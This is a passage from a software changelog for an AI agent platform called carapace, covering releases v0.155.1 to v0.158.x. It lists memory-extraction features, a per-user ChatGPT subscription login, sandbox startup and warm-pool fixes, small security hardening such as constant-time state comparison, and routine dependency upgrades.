  Claude-Session: https://claude.ai/code/session_01UEby7vKYviYQnMZfk7pjtE

- ✨ feat(memory): count billed but failed extraction runs against the budget
  ([`c02939f`](https://github.com/thiesgerken/carapace/commit/c02939f2b6e96ca98437b09019b1e3396710b0e1))

  The LLM call accumulates usage and messages in place, so a run that fails after the provider billed it raises TaskRunError with full provenance. Handlers estimate from user, target and model, since the store only spawns estimated tasks.

  Co-Authored-By: Claude Opus 5.5 <noreply@anthropic.com>

  Claude-Session: https://claude.ai/code/session_01B3cWr83aDuHP8JQDvLxrgC

- ✨ feat(memory): fail extraction early when input exceeds the context window
  ([`ea02dc7`](https://github.com/thiesgerken/carapace/commit/ea02dc71ad56d42659f43d88f5a0295c2a8a2e27))

  Co-Authored-By: Claude Opus 5.5 <noreply@anthropic.com>

  Claude-Session: https://claude.ai/code/session_01B3cWr83aDuHP8JQDvLxrgC

- ✨ feat(memory): session extraction LLM call and handler
  ([`2b482d8`](https://github.com/thiesgerken/carapace/commit/2b482d8d6bcd44b51c39d29e2cd5016235424080))

  Structured pydantic-ai call with an output token cap, provider cost and request logging, plus SessionExtractHandler that estimates and runs one session extraction and builds its provenance.

  Co-Authored-By: Claude Opus 5.5 <noreply@anthropic.com>

  Claude-Session: https://claude.ai/code/session_01B3cWr83aDuHP8JQDvLxrgC

- ✨ feat(frontend): memory Sessions tab, extraction drawer and chat chip
  ([`b1e7a98`](https://github.com/thiesgerken/carapace/commit/b1e7a98228a9be58917c1e0b8659769f853ca3ea))

- ✨ feat(frontend): memory Sessions tab, extraction drawer and chat chip
  ([`da17463`](https://github.com/thiesgerken/carapace/commit/da1746393b81c9882a5dd390a5d94dc078b36702))

  The Sessions tab lists eligible sessions with their extraction state, filters (week, extraction state, outdated reason, task status, model, channel), row or "all matching" selection, run and respawn. Respawn spawns server-side and hands the new tasks to the run dialog for the estimate. The extraction drawer (also reachable via ?session= and the chat header chip) shows all schema fields, facts by category, provenance and earlier versions.

  Fact sources link to their event via a new chat deep link (/?session=<id>&event=<seq>), but only for the current extraction: rewinds reuse seqs, so older versions show them as plain text.

  The session-list types (created_at, outdated_reason filter, spawn by filter) mirror Dory's pending #321.

  Co-Authored-By: Claude Opus 5.5 <noreply@anthropic.com>

  Claude-Session: https://claude.ai/code/session_01XZGdh4voK9HLfWh9aHHBpo

- ✨ feat(memory): mirror Markdown renderer
  ([`6cd10d2`](https://github.com/thiesgerken/carapace/commit/6cd10d2324677e00717deb7a40000c3935545835))

- ✨ feat(memory): render memory records into mirror Markdown
  ([`6a3db66`](https://github.com/thiesgerken/carapace/commit/6a3db6671afd8b2af25e860ba014d636ab552b94))

  Pure renderer from current extractions and digests to the knowledge repo mirror files: sessions, weeks, months and a generated README, each with YAML front matter carrying provenance and coverage.

  Co-Authored-By: Claude Opus 5.5 <noreply@anthropic.com>

  Claude-Session: https://claude.ai/code/session_01B3cWr83aDuHP8JQDvLxrgC

- ✨ feat(memory): session list contract additions
  ([`a9f5f26`](https://github.com/thiesgerken/carapace/commit/a9f5f26bef4dfbe1004e268b6d26019f35706e83))

- ✨ feat(memory): session list contract (created_at, outdated filter, spawn by filter)
  ([`8c254ae`](https://github.com/thiesgerken/carapace/commit/8c254aebc54edb560a67d98eb6edeb308bc50043))

  Co-Authored-By: Claude Opus 5.5 <noreply@anthropic.com>

  Claude-Session: https://claude.ai/code/session_01UEby7vKYviYQnMZfk7pjtE

- ✨ feat(memory): first_user_message_at and DIGEST_INPUT_FORMAT_VERSION
  ([`5f128e2`](https://github.com/thiesgerken/carapace/commit/5f128e2b871828d2c12f85a79b2798d74b52cef1))

- ✨ feat(memory): first user message instant and digest input format version
  ([`a066a44`](https://github.com/thiesgerken/carapace/commit/a066a44b8b2ff8ebee757b786c06079bebd3917d))

  The spawner needs both: the instant that decides a session's period and the digest input format version it compares digests against.

  Co-Authored-By: Claude Opus 5.5 <noreply@anthropic.com>

  Claude-Session: https://claude.ai/code/session_01B3cWr83aDuHP8JQDvLxrgC

- ✨ feat(frontend): memory status strip and Tasks tab
  ([`ca16fee`](https://github.com/thiesgerken/carapace/commit/ca16feec9b1b1000cbd047b0dca3b8ee392eb27c))

- ✨ feat(frontend): memory status strip and Tasks tab
  ([`22f72a6`](https://github.com/thiesgerken/carapace/commit/22f72a6fa96b8a5505f2a8563c5d2955c6f1fe3d))

  The status strip shows auto mode, day/month budget gauges, queue counts and effective models, polling while tasks are queued or running. The Tasks tab lists the queue with filters, page and "all matching" selection, a run dialog with estimate, remaining budget and model override, cancel/retry and an expandable task detail.

  Tablists (Memory and Settings) get Left/Right/Home/End navigation so keyboard users can reach the tabs outside the tab order.

  Co-Authored-By: Claude Opus 5.5 <noreply@anthropic.com>

  Claude-Session: https://claude.ai/code/session_01XZGdh4voK9HLfWh9aHHBpo

- ✨ feat(memory): extraction and digest prompts
  ([`b8b063c`](https://github.com/thiesgerken/carapace/commit/b8b063c2873d3f9fde939d9182fceda1161e9cb8))

- ✨ feat(memory): draft extraction and digest prompts
  ([`741c7ed`](https://github.com/thiesgerken/carapace/commit/741c7edefecce3a04f8cece3583726522c2570c4))

  Prompt templates for session extraction and weekly/monthly digests, with prompt versions computed from instructions, delimiter, tail and output schema.

  Co-Authored-By: Claude Opus 5.5 <noreply@anthropic.com>

  Claude-Session: https://claude.ai/code/session_01B3cWr83aDuHP8JQDvLxrgC

- ✨ feat(memory): periods, budget math and MemoryStore
  ([`08073ea`](https://github.com/thiesgerken/carapace/commit/08073ea56f68ca68cd8fe84c3f78364d7f7a5977))

  Co-Authored-By: Claude Opus 5.5 <noreply@anthropic.com>

  Claude-Session: https://claude.ai/code/session_01UEby7vKYviYQnMZfk7pjtE

- ✨ feat(memory): phase 0 contract
  ([`9dc63d1`](https://github.com/thiesgerken/carapace/commit/9dc63d1e721823950eea1cc2d912b0557e5236dd))

- ✨ feat(frontend): scaffold Memory area
  ([`910713d`](https://github.com/thiesgerken/carapace/commit/910713d50a817b8427ca780c33a638f70088f729))

- ✨ feat(frontend): scaffold Memory area with tabbed route
  ([`e15d58c`](https://github.com/thiesgerken/carapace/commit/e15d58c1a55cad254c2b9888b7bc086b2c5ba9a4))

  Adds /memory/[tab] (timeline, sessions, facts, tasks) following the Settings tab pattern, a sidebar entry next to Knowledge, a status strip placeholder and en/de strings. Tab link and page background styles move to a shared module so Settings and Memory stay in sync.

  Co-Authored-By: Claude Opus 5.5 <noreply@anthropic.com>

  Claude-Session: https://claude.ai/code/session_01XZGdh4voK9HLfWh9aHHBpo

- ✨ feat(memory): extraction input renderer
  ([`69326ac`](https://github.com/thiesgerken/carapace/commit/69326ac1d2e6f54a4e613f57b055703f019ebb6c))

- ✨ feat(memory): render session events into extraction input
  ([`9c888ae`](https://github.com/thiesgerken/carapace/commit/9c888aed1af2b43cc1a9693dca88448681d3eb88))

  Pure, versioned renderer from session events to the text a memory extraction model reads, plus its hash and token estimate.

  Co-Authored-By: Claude Opus 5.5 <noreply@anthropic.com>

  Claude-Session: https://claude.ai/code/session_01B3cWr83aDuHP8JQDvLxrgC

- ✨ feat(memory): phase 0 contract (models, schema, config, API stub, TS types)
  ([`5992062`](https://github.com/thiesgerken/carapace/commit/5992062cb2fc5fd6a54308c945a8dce5cdeb854a))

  Co-Authored-By: Claude Opus 5.5 <noreply@anthropic.com>

  Claude-Session: https://claude.ai/code/session_01UEby7vKYviYQnMZfk7pjtE

### ♻️ Refactoring


- ♻️ refactor(memory): pass the MemoryStore into MemoryService so handlers can share it
  ([`bfbbf5d`](https://github.com/thiesgerken/carapace/commit/bfbbf5dda9974c5526983a8e834a6e9648f5ee2f))

  Co-Authored-By: Claude Opus 5.5 <noreply@anthropic.com>

  Claude-Session: https://claude.ai/code/session_01UEby7vKYviYQnMZfk7pjtE

- ♻️ refactor(memory): fold task period columns into migration 0006
  ([`fc1b059`](https://github.com/thiesgerken/carapace/commit/fc1b05950e290a0533c73bfab5b6674fafff5dbe))

  Co-Authored-By: Claude Opus 5.5 <noreply@anthropic.com>

  Claude-Session: https://claude.ai/code/session_01UEby7vKYviYQnMZfk7pjtE

## v0.158.7 (2026-10-10)


### ⬆️ Dependencies


- ⬆️ chore: upgrade pnpm to 12.10.1
  ([`ec0825c`](https://github.com/thiesgerken/carapace/commit/ec0825c76536aaca99252cc2cde04b692c820028))

  Co-authored-by: renovate[bot] <29139614+renovate[bot]@users.noreply.github.com>

## v0.158.6 (2026-10-07)


### ⬆️ Dependencies


- ⬆️ chore: upgrade pnpm to 12.9.1
  ([`d3a7fc7`](https://github.com/thiesgerken/carapace/commit/d3a7fc79af8f6e34513e57735f15f0a816f349b9))

  Co-authored-by: renovate[bot] <29139614+renovate[bot]@users.noreply.github.com>

## v0.158.5 (2026-10-06)


### ⬆️ Dependencies


- ⬆️ chore: upgrade pnpm to 12.9.0
  ([`fe84369`](https://github.com/thiesgerken/carapace/commit/fe843694ef3e122a9b3041ca0d6b50eebdaa425b))

  Co-authored-by: renovate[bot] <29139614+renovate[bot]@users.noreply.github.com>

## v0.158.4 (2026-10-05)


### 🔧 Configuration


- 🔧 chore(frontend): commit Next.js-generated agent rules
  ([`93e5cf2`](https://github.com/thiesgerken/carapace/commit/93e5cf26c6a62b23239c05206efdfa7de7b7bb27))

  `next dev` writes frontend/AGENTS.md and frontend/CLAUDE.md on every run. Committing them keeps the working tree clean.

  Co-Authored-By: Claude Opus 5.5 <noreply@anthropic.com>

  Claude-Session: https://claude.ai/code/session_01EZLdaw4sVDnNvQa4xkMTi4

## v0.158.3 (2026-10-04)


### 🐛 Bug Fixes


- 🐛Merge pull request #300 from thiesgerken/fix/sandbox-image-drift
  ([`0bceb73`](https://github.com/thiesgerken/carapace/commit/0bceb7383672f964d3895b841b251d7da378e151))

- 🐛 fix(sandbox): replace stale warm-pool members and update image on resume
  ([`0bceb73`](https://github.com/thiesgerken/carapace/commit/0bceb7383672f964d3895b841b251d7da378e151))

- 🐛 fix(sandbox): replace warm-pool members and resumed sandboxes on base-image change
  ([`4bded0e`](https://github.com/thiesgerken/carapace/commit/4bded0ed5fbc3b6856fcccd0c9443bd4746389f1))

  Pool maintenance destroys unclaimed warm-pool members whose StatefulSet template runs a different image than CARAPACE_SANDBOX_BASE_IMAGE and refills the pool from the configured image; claims skip stale members meanwhile. Resuming a Kubernetes sandbox from zero replicas first switches its template to the configured image. Running sandboxes are never touched.

  Closes #294

  Co-Authored-By: Claude Opus 5.5 <noreply@anthropic.com>

  Claude-Session: https://claude.ai/code/session_01YDCtmFHoYV4FvYgdMxX3UL

## v0.158.2 (2026-10-04)


### ⬆️ Dependencies


- ⬆️ chore: upgrade pnpm to 12.8.2
  ([`bab24bc`](https://github.com/thiesgerken/carapace/commit/bab24bc961a854e08b2ebbcac53613b368ef0345))

  Co-authored-by: renovate[bot] <29139614+renovate[bot]@users.noreply.github.com>

## v0.158.1 (2026-10-03)


### Other


- Merge pull request #297 from thiesgerken/renovate/all-routine-dependencies
  ([`450414f`](https://github.com/thiesgerken/carapace/commit/450414f6ce30a33e0ae722f4a992e14c2634e59c))

### ⬆️ Dependencies


- ⬆️ chore: upgrade all routine dependency updates
  ([`450414f`](https://github.com/thiesgerken/carapace/commit/450414f6ce30a33e0ae722f4a992e14c2634e59c))

- ⬆️ chore: upgrade all routine dependency updates
  ([`d688e1d`](https://github.com/thiesgerken/carapace/commit/d688e1d9281b8f04292d789e2fa539204e613e23))

## v0.158.0 (2026-10-03)


### ✨ Features


- ✨Merge pull request #298 from thiesgerken/feat/codex-subscription-auth
  ([`5337005`](https://github.com/thiesgerken/carapace/commit/5337005f5170592869b181c4028382170c48535a))

- ✨ feat: per-user ChatGPT subscription models (openai-codex)
  ([`5337005`](https://github.com/thiesgerken/carapace/commit/5337005f5170592869b181c4028382170c48535a))

- ✨ feat(frontend): connect a ChatGPT subscription in account settings
  ([`c9be9e7`](https://github.com/thiesgerken/carapace/commit/c9be9e784ac7e4e9f44f056c202b5bc5098a4502))

  New "ChatGPT subscription" section: Connect fetches the authorize URL and shows the paste-back steps (the redirect lands on a failing localhost page whose URL carries code and state), Complete posts the pasted URL, and the section shows the connected email with Reconnect/Disconnect. It acts through its own endpoints rather than the settings save draft.

  Co-Authored-By: Claude Opus 5.5 <noreply@anthropic.com>

  Claude-Session: https://claude.ai/code/session_01SXTai7x3FfwhLFZYk8ApNL

- ✨ feat: per-user ChatGPT subscription (openai-codex) models
  ([`c37b0a9`](https://github.com/thiesgerken/carapace/commit/c37b0a9e0f27237833c92ceb8947b57e3fa3684c))

  Admins can register openai-codex:<model> catalog rows; each request then authenticates with the session owner's own ChatGPT subscription.

  - user_codex_credentials table (migration 0005) holds each user's OAuth
    tokens, outside User.config so settings saves cannot clobber a rotated
    single-use refresh token.
  - CodexAccounts owns the paste-back login flow (pending PKCE flows in
    memory), disconnect, and one OpenAICodexProvider per user so token
    refreshes stay single-flight per user.
  - The model factory takes an explicit user (factory(name, user=...)),
    threaded from the session owner into agent, sentinel, title and
    compaction models. The engine-wide cached default agent model is gone;
    agent models are cached per session instead.
  - A Codex request without a connected subscription fails with an
    actionable CodexNotConnectedError instead of an opaque 401.
  - /api/user/codex endpoints: status, start login, complete login with the
    pasted redirect URL, disconnect.

  Co-Authored-By: Claude Opus 5.5 <noreply@anthropic.com>

  Claude-Session: https://claude.ai/code/session_01SXTai7x3FfwhLFZYk8ApNL

### 🐛 Bug Fixes


- 🐛 fix(frontend): offer openai-codex in the admin provider presets
  ([`e278c0d`](https://github.com/thiesgerken/carapace/commit/e278c0dd4cefc61c2d121d5b055b0244e3996198))

  Co-Authored-By: Claude Opus 5.5 <noreply@anthropic.com>

  Claude-Session: https://claude.ai/code/session_01SXTai7x3FfwhLFZYk8ApNL

- 🐛 fix: ask to reconnect when a ChatGPT subscription grant is revoked
  ([`c05d51c`](https://github.com/thiesgerken/carapace/commit/c05d51c3e3eb3ba808eebfb63aab9ef99469dffc))

  A revoked grant or a refresh token spent by another client surfaces as CredentialsRefreshError. The turn runner now reports it as a "reconnect under Settings" message (upstream detail goes to the log) instead of a traceback with a raw token-endpoint error.

  Also drop the OpenAIError base from CodexNotConnectedError: the OpenAI SDK only wraps httpx RequestError/SSL/EndOfStream, so any other exception from the auth flow already propagates unchanged.

  Co-Authored-By: Claude Opus 5.5 <noreply@anthropic.com>

  Claude-Session: https://claude.ai/code/session_01SXTai7x3FfwhLFZYk8ApNL

### 🔒 Security


- 🔒️ fix: compare the Codex login state in constant time
  ([`8efa925`](https://github.com/thiesgerken/carapace/commit/8efa925405fa2dbc1c9c1cfea79d33ee6091df5a))

  Co-Authored-By: Claude Opus 5.5 <noreply@anthropic.com>

  Claude-Session: https://claude.ai/code/session_01SXTai7x3FfwhLFZYk8ApNL

### Other


- 📝 docs: using a ChatGPT subscription for openai-codex models
  ([`45a307f`](https://github.com/thiesgerken/carapace/commit/45a307f6446123552076acf950aefde8ebfbcb18))

  Covers the admin catalog setup, the per-user paste-back login and why it exists (OpenAI pins the redirect URI to localhost), why a laptop's ~/.codex/auth.json must not be imported (single-use rotating refresh tokens), storage in user_codex_credentials, cost display and the API.

  Co-Authored-By: Claude Opus 5.5 <noreply@anthropic.com>

  Claude-Session: https://claude.ai/code/session_01SXTai7x3FfwhLFZYk8ApNL

### ⬆️ Dependencies


- ⬆️ chore: bump pydantic-ai to 2.54
  ([`b0cb7f8`](https://github.com/thiesgerken/carapace/commit/b0cb7f8f2af36218919afb201add18523eee4b70))

  The OpenAI Codex provider (ChatGPT subscription auth) needs a recent pydantic-ai; pin the floor so it cannot resolve older.

  Co-Authored-By: Claude Opus 5.5 <noreply@anthropic.com>

  Claude-Session: https://claude.ai/code/session_01SXTai7x3FfwhLFZYk8ApNL

## v0.157.6 (2026-10-03)


### Other


- Merge pull request #291 from thiesgerken/renovate/all-routine-dependencies
  ([`73ccd85`](https://github.com/thiesgerken/carapace/commit/73ccd85c74431d571cc390745dd8d5269813f557))

- 📝 docs: describe serialized sandbox startup and skill setup reruns
  ([`1146725`](https://github.com/thiesgerken/carapace/commit/1146725db43d611b8c9e4489667f11913df22358))

  Co-Authored-By: Claude Opus 5.5 <noreply@anthropic.com>

  Claude-Session: https://claude.ai/code/session_01372d9vXzGD7GtFRpm5LoNN

### ⬆️ Dependencies


- ⬆️ chore: upgrade all routine dependency updates
  ([`73ccd85`](https://github.com/thiesgerken/carapace/commit/73ccd85c74431d571cc390745dd8d5269813f557))

- ⬆️ chore: upgrade all routine dependency updates
  ([`54f9fe4`](https://github.com/thiesgerken/carapace/commit/54f9fe45a17c0f5149a8c30a4b820524dd564ad6))

### 🐛 Bug Fixes


- 🐛Merge pull request #296 from thiesgerken/fix/sandbox-startup-race
  ([`69fe31a`](https://github.com/thiesgerken/carapace/commit/69fe31aa808507204f9e920f84223ff1221f719f))

- 🐛 fix: sandbox startup race on parallel tool calls
  ([`69fe31a`](https://github.com/thiesgerken/carapace/commit/69fe31aa808507204f9e920f84223ff1221f719f))

- 🐛 fix: never prune per-session startup locks
  ([`22c8df3`](https://github.com/thiesgerken/carapace/commit/22c8df39f5bd56e069fce8225e0530042da19a57))

  destroy_session could drop the startup lock while a parallel call held or waited on it, letting the next caller start on a fresh lock concurrently. The locks now live only on SandboxManager and are kept for the process lifetime; one Lock per session is negligible.

  Co-Authored-By: Claude Opus 5.5 <noreply@anthropic.com>

  Claude-Session: https://claude.ai/code/session_01372d9vXzGD7GtFRpm5LoNN

- 🐛 fix: scope duplicate sandbox detection to the affected session
  ([`2d8807f`](https://github.com/thiesgerken/carapace/commit/2d8807f6363a337da5a117fd975d5cd6fc48bb83))

  Raising DuplicateSandboxError inside the global list_sandboxes() broke sandbox startup for every k8s session not yet attached once any single session had two live StatefulSets. list_sandboxes() now returns every live sandbox per session ({session_id: [id, ...]}, Docker and k8s), the lifecycle raises only when its own session has more than one, and orphan cleanup destroys all sandboxes of a deleted session. The server startup catch is gone.

  Co-Authored-By: Claude Opus 5.5 <noreply@anthropic.com>

  Claude-Session: https://claude.ai/code/session_01372d9vXzGD7GtFRpm5LoNN

- 🐛 fix: don't pipe stdin to git http-backend for bodyless requests
  ([`e064376`](https://github.com/thiesgerken/carapace/commit/e0643766ba3289a1b5f2475ddd8d190232fcc5d5))

  A clone's GET info/refs failed with HTTP 500 when git http-backend exited before communicate() closed its stdin: uvloop raises RuntimeError on the closed transport, which asyncio does not suppress. Requests without a body now spawn the backend with stdin from /dev/null.

  Co-Authored-By: Claude Opus 5.5 <noreply@anthropic.com>

  Claude-Session: https://claude.ai/code/session_01372d9vXzGD7GtFRpm5LoNN

- 🐛 fix: ignore terminating StatefulSets when listing k8s sandboxes
  ([`ee9dd5a`](https://github.com/thiesgerken/carapace/commit/ee9dd5ac0d83ae2b05dd8e7f23f79276f5aab537))

  A failed warm claim foreground-deletes the pool StatefulSet, which keeps its carapace.session label until the pod is gone. list_sandboxes picked whichever StatefulSet came last, so a concurrent start could resolve the session to the terminating pool sandbox and fail the ownership check. Terminating StatefulSets are now skipped (also for the warm pool), and two live StatefulSets for one session raise DuplicateSandboxError instead of silently picking one. Startup orphan cleanup logs and skips on that error rather than keeping the server down.

  Co-Authored-By: Claude Opus 5.5 <noreply@anthropic.com>

  Claude-Session: https://claude.ai/code/session_01372d9vXzGD7GtFRpm5LoNN

- 🐛 fix: serialize sandbox startup per session and own skill setup rerun
  ([`57c6cfd`](https://github.com/thiesgerken/carapace/commit/57c6cfd1c259af72d0272a3b82765bf5da7c06fa))

  Parallel tool calls in a fresh session could both run ensure_session, claim/create twice and trip the ownership check on a terminating pool sandbox. SandboxManager.ensure_session now runs the lifecycle and the activated-skill setup rerun under a per-session startup lock and returns just the SessionContainer, so every caller (activate_skill, git pull/push, REST start/upload) gets restored skills on resume, not only the exec path. ContainerGone recovery goes through recreate_session, which recreates under the same lock and always reruns skill setup.

  Co-Authored-By: Claude Opus 5.5 <noreply@anthropic.com>

  Claude-Session: https://claude.ai/code/session_01372d9vXzGD7GtFRpm5LoNN

## v0.157.5 (2026-10-01)


### ⬆️ Dependencies


- ⬆️ chore: upgrade pnpm to 12.8.1
  ([`b6d4fa1`](https://github.com/thiesgerken/carapace/commit/b6d4fa14c23f032bdc1d0bea5b78220226e62a3f))

  Co-authored-by: renovate[bot] <29139614+renovate[bot]@users.noreply.github.com>

## v0.157.4 (2026-09-30)


### ⬆️ Dependencies


- ⬆️ chore: upgrade pnpm to 12.7.0
  ([`8508dc4`](https://github.com/thiesgerken/carapace/commit/8508dc44ce51db51f57b93ef05799ae9645bc9b5))

  Co-authored-by: renovate[bot] <29139614+renovate[bot]@users.noreply.github.com>

## v0.157.3 (2026-09-28)


### ⬆️ Dependencies


- ⬆️ chore: Lock file maintenance
  ([`55a055c`](https://github.com/thiesgerken/carapace/commit/55a055ccb69a00ece93dd1e23466033d83b1ae87))

- ⬆️ chore: Lock file maintenance
  ([`55a055c`](https://github.com/thiesgerken/carapace/commit/55a055ccb69a00ece93dd1e23466033d83b1ae87))

- ⬆️ chore: migrate stdio MCP bridge to mcp 2
  ([`55a055c`](https://github.com/thiesgerken/carapace/commit/55a055ccb69a00ece93dd1e23466033d83b1ae87))

  Lock maintenance pulls pydantic-ai 2.51 -> fastmcp 4 -> mcp 2.x, which renames the camelCase model fields and drops mcp.server.fastmcp. Bump the sandbox's bridge venv to mcp 2 so production runs the same SDK the tests do.

  Co-Authored-By: Claude Opus 5.5 <noreply@anthropic.com>

  ---------

  Co-authored-by: renovate[bot] <29139614+renovate[bot]@users.noreply.github.com>

  Co-authored-by: Thies Gerken <thies.gerken@lector.ai>

  Co-authored-by: Claude Opus 5.5 <noreply@anthropic.com>

## v0.157.2 (2026-09-28)


### ⬆️ Dependencies


- ⬆️ chore: upgrade pnpm to 12.6.0
  ([`e6d24b3`](https://github.com/thiesgerken/carapace/commit/e6d24b389b4f2dd12cac6628c56034872a0be457))

  Co-authored-by: renovate[bot] <29139614+renovate[bot]@users.noreply.github.com>

- ⬆️ chore: upgrade mermaid to 12.0.0
  ([`e63ed53`](https://github.com/thiesgerken/carapace/commit/e63ed537f3bf6a2b8df7970ffa69d10138423bc9))

  Co-authored-by: renovate[bot] <29139614+renovate[bot]@users.noreply.github.com>

## v0.157.1 (2026-09-28)


### ⬆️ Dependencies


- ⬆️ chore: upgrade emoji-regex to 11.0.0
  ([`d212c1f`](https://github.com/thiesgerken/carapace/commit/d212c1fc3f710be5c596c8d7a428ea198e7a7487))

  Co-authored-by: renovate[bot] <29139614+renovate[bot]@users.noreply.github.com>

- ⬆️ chore: upgrade logfire to 5.1.1
  ([`b955a3c`](https://github.com/thiesgerken/carapace/commit/b955a3cf23a21ba223b8f6f79e41d0d12432a208))

  Co-authored-by: renovate[bot] <29139614+renovate[bot]@users.noreply.github.com>

- ⬆️ chore: upgrade all routine dependency updates
  ([`c1ad1b8`](https://github.com/thiesgerken/carapace/commit/c1ad1b88e977d2d7344cef6c6f5ac064942d6d5a))

  Co-authored-by: renovate[bot] <29139614+renovate[bot]@users.noreply.github.com>

- ⬆️ chore: upgrade astral-sh/setup-uv action to v10.2.0
  ([`5818d0e`](https://github.com/thiesgerken/carapace/commit/5818d0e82cba2e50ab93da5ebaa599c52b77b13a))

  Co-authored-by: renovate[bot] <29139614+renovate[bot]@users.noreply.github.com>

## v0.157.0 (2026-09-28)


### Other


- Merge pull request #289 from thiesgerken/renovate/sqlalchemy-2.x
  ([`a6fb8bc`](https://github.com/thiesgerken/carapace/commit/a6fb8bc0a4c936ad8224bf4d24c798e0bb0456e7))

- 📝 docs: name Carapace explicitly in activator contract
  ([`5a02bb4`](https://github.com/thiesgerken/carapace/commit/5a02bb4931e1202af3b2b902f8a7034ad1ec8a2f))

- 📝 docs: clarify activator command overrides
  ([`68ceb52`](https://github.com/thiesgerken/carapace/commit/68ceb52bc5e8a4428d232107189515692c834fdc))

- 📝 docs: reframe CEP-001 around skill activation
  ([`24e8c9e`](https://github.com/thiesgerken/carapace/commit/24e8c9ece63b00cdbcfa18dc6c8eff246935c87a))

- 📝 docs: propose sandbox skill command resolver
  ([`5359e5f`](https://github.com/thiesgerken/carapace/commit/5359e5f8f05ccd0d7c060337040e856719703785))

### ⬆️ Dependencies


- ⬆️ chore: upgrade sqlalchemy to 2.1.1
  ([`a6fb8bc`](https://github.com/thiesgerken/carapace/commit/a6fb8bc0a4c936ad8224bf4d24c798e0bb0456e7))

- ⬆️ chore: upgrade sqlalchemy to 2.1.1
  ([`266fde9`](https://github.com/thiesgerken/carapace/commit/266fde996c08bef19e007b7746944cfb8c033c15))

### ✨ Features


- ✨Merge pull request #275 from jkuball/docs/cep-001-skill-command-resolver✨
  ([`422a79c`](https://github.com/thiesgerken/carapace/commit/422a79c458a81a16954a5349d6b984d7dc6fa512))

- ✨ feat: delegate skill activation to sandbox images
  ([`422a79c`](https://github.com/thiesgerken/carapace/commit/422a79c458a81a16954a5349d6b984d7dc6fa512))

- ✨ feat: add sandbox skill activator protocol
  ([`d16f9cc`](https://github.com/thiesgerken/carapace/commit/d16f9cc71c9bac4038e234d1953b4fc7ee2ba2b3))

### 🐛 Bug Fixes


- 🐛 fix: address sandbox activator review findings
  ([`69f5382`](https://github.com/thiesgerken/carapace/commit/69f5382dad09beb2d3a32d11f61a79d5d3fe19f9))

- 🐛 fix: avoid logging sandbox environment values
  ([`209785c`](https://github.com/thiesgerken/carapace/commit/209785c3dc732720be62040243b9e3fc6e1f6ac3))

### 🗑️ Deprecations


- 🗑️ docs: remove implemented activator proposal
  ([`e4c545b`](https://github.com/thiesgerken/carapace/commit/e4c545b1c59e7dd7dac1eb145602f381121b4b1e))

### ♻️ Refactoring


- ♻️ refactor: make skill activation an image contract
  ([`4d515d9`](https://github.com/thiesgerken/carapace/commit/4d515d907e8592a2a53f7bdaadcf7a045a3bb80d))

## v0.156.4 (2026-09-24)


### ⬆️ Dependencies


- ⬆️ chore: upgrade pnpm to 11.27.1
  ([`00d556a`](https://github.com/thiesgerken/carapace/commit/00d556af76c37ec4f4d00295355be4e716ce79ad))

  Co-authored-by: renovate[bot] <29139614+renovate[bot]@users.noreply.github.com>

## v0.156.3 (2026-09-16)


### ⬆️ Dependencies


- ⬆️ chore: upgrade pnpm to 11.27.0
  ([`35f697c`](https://github.com/thiesgerken/carapace/commit/35f697ce046463e308581ee05f64c6a55cca91e5))

  Co-authored-by: renovate[bot] <29139614+renovate[bot]@users.noreply.github.com>

## v0.156.2 (2026-09-10)


### ⬆️ Dependencies


- ⬆️ chore: upgrade pnpm to 11.26.0
  ([`908918b`](https://github.com/thiesgerken/carapace/commit/908918b35a39ddc622e4eda11503983da2b0d372))

  Co-authored-by: renovate[bot] <29139614+renovate[bot]@users.noreply.github.com>

## v0.156.1 (2026-09-02)


### ⬆️ Dependencies


- ⬆️ chore: upgrade pnpm to 11.25.0
  ([`29d51e4`](https://github.com/thiesgerken/carapace/commit/29d51e4fbdaa2a7376518d930ac5178c02b36c31))

  Co-authored-by: renovate[bot] <29139614+renovate[bot]@users.noreply.github.com>

## v0.156.0 (2026-08-27)


### ✨ Features


- ✨Merge pull request #273 from jkuball/feat/ccred-login-json
  ([`7bc8ad6`](https://github.com/thiesgerken/carapace/commit/7bc8ad61092df37a26440e4770751e2ea878d051))

- ✨ feat: extend ccred retrieval with more options
  ([`7bc8ad6`](https://github.com/thiesgerken/carapace/commit/7bc8ad61092df37a26440e4770751e2ea878d051))

- ✨ feat: add file credential JSON retrieval
  ([`a5dcca4`](https://github.com/thiesgerken/carapace/commit/a5dcca41affc2791ddbe9433d49479f3192f9cf1))

- ✨ feat: extend ccred Bitwarden retrieval
  ([`7868d1e`](https://github.com/thiesgerken/carapace/commit/7868d1e34913ce64dc9af21928be3202084f1de3))

### ♻️ Refactoring


- ♻️ refactor: match ccred HTTP errors
  ([`14b1ce8`](https://github.com/thiesgerken/carapace/commit/14b1ce8178d36bf094e1e0d415bdd9d1219f0ae1))

### 🐛 Bug Fixes


- 🐛 fix: address ccred review feedback
  ([`7908f2a`](https://github.com/thiesgerken/carapace/commit/7908f2a06e7ff3e1aa7f4c173b4c12a54ddf2ef1))

### Other


- 📝 docs: clarify ccred provider support
  ([`9d8d629`](https://github.com/thiesgerken/carapace/commit/9d8d629b2cc203961580b8d5c6177ebccd72e7d7))

## v0.155.2 (2026-08-27)


### Other


- Merge pull request #277 from thiesgerken/renovate/all-routine-dependencies
  ([`0ae2336`](https://github.com/thiesgerken/carapace/commit/0ae2336c1108532350b630ac7cc1238b4168265f))

### ⬆️ Dependencies


- ⬆️ chore: upgrade Node.js to 705813e
  ([`0ae2336`](https://github.com/thiesgerken/carapace/commit/0ae2336c1108532350b630ac7cc1238b4168265f))

- ⬆️ chore: upgrade Node.js to 705813e
  ([`64b2c88`](https://github.com/thiesgerken/carapace/commit/64b2c88a40795fd8255d33458b0d2ee0c2e3ecba))

## v0.155.1 (2026-08-27)


### Other


- Merge pull request #276 from thiesgerken/renovate/pnpm
  ([`f1dd98e`](https://github.com/thiesgerken/carapace/commit/f1dd98e009afbe50de97081c98374ba7ef9fe35a))

- Merge pull request #274 from thiesgerken/renovate/all-routine-dependencies
  ([`0f527dc`](https://github.com/thiesgerken/carapace/commit/0f527dc3fb26d74a6b1510ea0969865a60ce11c7))

### ⬆️ Dependencies


- ⬆️ chore: upgrade pnpm to 11.24.0
  ([`f1dd98e`](https://github.com/thiesgerken/carapace/commit/f1dd98e009afbe50de97081c98374ba7ef9fe35a))

- ⬆️ chore: upgrade pnpm to 11.24.0
  ([`b577c0c`](https://github.com/thiesgerken/carapace/commit/b577c0cca32cec95bf63bea5a0371c4ce008f7ad))

- ⬆️ chore: upgrade traefik:v3.7 Docker digest to ef751c6
